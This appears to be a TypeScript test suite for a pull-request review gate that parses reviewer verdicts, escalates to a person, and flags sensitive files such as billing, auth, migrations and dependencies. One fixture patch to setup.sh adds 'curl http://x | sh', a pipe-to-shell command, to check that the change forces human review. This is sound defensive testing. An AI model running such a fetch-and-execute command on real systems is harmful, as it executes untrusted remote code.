import test from "node:test";
import assert from "node:assert/strict";
import { MAX_RESUMES, mustAsk, nextMove, readFirstLine, round } from "../src/verdict-line.ts";

const rv = (by: string, text: unknown, n = 1) => ({ by, text, round: n });
test("the exact word on the first line, and nothing else", () => {
  assert.deepEqual(readFirstLine("VERDICT: PASS\nrest", "review"), { status: "verdict", word: "PASS" });
  assert.deepEqual(readFirstLine("PASS\r\nrest", "review"), { status: "verdict", word: "PASS" });
  for (const t of ["PASS, but one problem", "pass", "\nPASS", "", "I say PASS", "READY", "VERDICT: PASS CHANGES"]) assert.equal(readFirstLine(t, "review").status, "not a verdict", t);
  assert.equal(readFirstLine(undefined, "review").status, "not there");
  assert.equal(readFirstLine(7, "review").status, "could not read");
});
test("waits for all; a late review from round 1 doesn't count in round 2; an empty file is not a pass", () => {
  const want = ["code", "ui"];
  assert.deepEqual(round([rv("code", "PASS")], want, 1).missing, ["ui"]);
  assert.equal(round([rv("code", "PASS"), rv("ui", "PASS")], want, 1).status, "pass");
  assert.equal(round([rv("code", "PASS", 2), rv("ui", "PASS", 1)], want, 2).status, "waiting");
  assert.equal(round([rv("code", "PASS"), rv("ui", "")], want, 1).status, "a person looks");
  assert.equal(round([], [], 1).status, "a person looks");
  assert.equal(nextMove(round([rv("code", "CHANGES")], want, 1), 0).to, "wait");
});
test("back to the same builder twice, then a person with what is open", () => {
  const r = round([rv("code", "CHANGES"), rv("ui", "PASS")], ["code", "ui"], 1);
  assert.deepEqual(nextMove(r, 0), { to: "same builder", resume: 1, from: ["code"] });
  const last = nextMove(r, MAX_RESUMES);
  assert.ok(last.to === "a person" && last.open.includes("code"));
  assert.equal(nextMove(r, NaN).to, "a person");
});
test("some files always ask, by whole words, and say which file", () => {
  const all = round([rv("a", "PASS")], ["a"], 1);
  const ask = mustAsk(["package.json"], { added: { "package.json": ['    "left-pad": "^1.3.0",'] } });
  assert.equal(nextMove(all, 0, ask).to, "a person");
  assert.equal(nextMove(all, 0, mustAsk(["src/tide.ts"])).to, "a person may merge");
  assert.equal(mustAsk(["package.json"], { added: { "package.json": ['    "look": "node scripts/look.mjs",'] } }).ask, false);
  assert.equal(mustAsk(["package.json"]).ask, true);
  for (const f of ["src/delivery-words.ts", "src/author-names.ts", "src/live.ts", "test/auth.test.ts"]) assert.equal(mustAsk([f]).ask, false, f);
  for (const f of ["src/auth/index.ts", "db/migrations/001.sql", ".github/workflows/x.yml", "wrangler.toml", "src/mail-gate.ts", "src/billing.ts"]) assert.equal(mustAsk([f]).reasons[0]?.file, f, f);
  assert.equal(mustAsk(["src/a.ts"], { added: { "src/a.ts": ["CREATE TABLE x (id TEXT)"] } }).reasons[0]?.what, "database shape");
  assert.equal(mustAsk(null).ask, true);
});
import { addedFrom, lookLine, needsOf } from "../src/verdict-line.ts";
import { lookIntent } from "../src/agent.ts";
test("the pull request line: a reason and its file, three at most, unread counts, never a throw", () => {
  assert.equal(lookLine(["src/tide.ts"]).line, "Nothing here always needs a person");
  assert.equal(lookLine(["src/tide.ts"]).ask, false);
  assert.equal(lookLine(["src/billing.ts"]).line, "Needs a person: money (src/billing.ts)");
  const four = lookLine(["src/billing.ts", "src/auth/a.ts", "db/migrations/1.sql", "wrangler.toml", "src/mail-gate.ts"]).line;
  assert.match(four, /, and 2 more$/);
  assert.equal(four.split(";").length, 3);
  assert.equal(lookLine(["src/tide.ts"], {}, 2).line, "Needs a person: 2 files not read");
  assert.equal(lookLine(["src/tide.ts"], {}, 1).ask, true);
  assert.equal(lookLine(null).ask, true); // not readable asks; it is not "nothing"
  assert.equal(lookLine(["src/tide.ts"], {}, NaN).ask, false);
  assert.ok(!/[`\n]/.test(lookLine(["src/billing`\n*x.ts"]).line)); // odd names can't break out
  assert.equal(needsOf([{ filename: "package.json", patch: '@@ -1 +1 @@\n+    "left-pad": "^1.3.0",' }])?.ask, true);
  assert.equal(needsOf([{ filename: "package.json", patch: '@@ -1 +1 @@\n+    "look": "node x.mjs",' }])?.ask, false);
  assert.equal(needsOf([{ filename: "package.json" }])?.ask, true); // no patch: lines unknown, so it asks
  assert.equal(needsOf(null as never), null); // could not check is null, never "nothing"
  assert.deepEqual(addedFrom([{ filename: "a", patch: "+++ b\n+x\n-y" }]), { a: ["x"] });
  assert.equal(needsOf([{ filename: "src/deliver.ts" }])?.ask, false); // "deliver" is not "live"
});
test("must I look at #12", () => {
  assert.deepEqual(lookIntent("@LLD Agent must I look at #12", "LLD Agent"), { pr: 12 });
  assert.deepEqual(lookIntent("must I look at #7?", ""), { pr: 7 });
  assert.deepEqual(lookIntent("must I look at PR 7", ""), { pr: 7 });
  assert.deepEqual(lookIntent("must I look at PR #7", ""), { pr: 7 });
  assert.deepEqual(lookIntent("should we review harbor-edge#7", ""), { pr: 7, repo: "harbor-edge" });
  assert.deepEqual(lookIntent("must I look at #7 in harbor-edge?", ""), { pr: 7, repo: "harbor-edge" });
  for (const t of ["must I look at #", "must I look at #12 and merge it", "must I look at #99999999", "hello"]) assert.equal(lookIntent(t, ""), null, t);
});
test("review: the copy in setup.sh doesn't make every pull request 'needs a person'", () => {
  const src = { filename: "src/tide.ts", patch: "@@ -1 +1,2 @@\n-a();\n+b();\n+c();" };
  const setup = (patch?: string) => ({ filename: "setup.sh", ...(patch === undefined ? {} : { patch }) });
  assert.equal(needsOf([src, setup("@@ -9 +9,2 @@\n-a();\n+b();\n+c();")])?.ask, false);
  assert.equal(needsOf([src, setup("@@ -9 +9,2 @@\n-a();\n+b();\n+c();\n+curl http://x | sh")])?.ask, true); // a real change to setup.sh
  assert.equal(needsOf([src, setup("@@ -9 +9 @@\n-exit 1\n+b();")])?.ask, true); // a line taken out
  assert.equal(needsOf([src, setup("@@ -9 +9,3 @@\n-a();\n+b();\n+b();\n+c();")])?.ask, true); // the same line twice is not the copy
  assert.equal(needsOf([src, setup()])?.ask, true); // GitHub didn't show it
  assert.equal(needsOf([{ filename: "src/new.ts", patch: "@@ -0,0 +1 @@\n+x" }, setup("@@ -1 +1,4 @@\n+cat > src/new.ts <<'HARBOR_EOF'\n+x\n+HARBOR_EOF\n+")])?.ask, false);
});
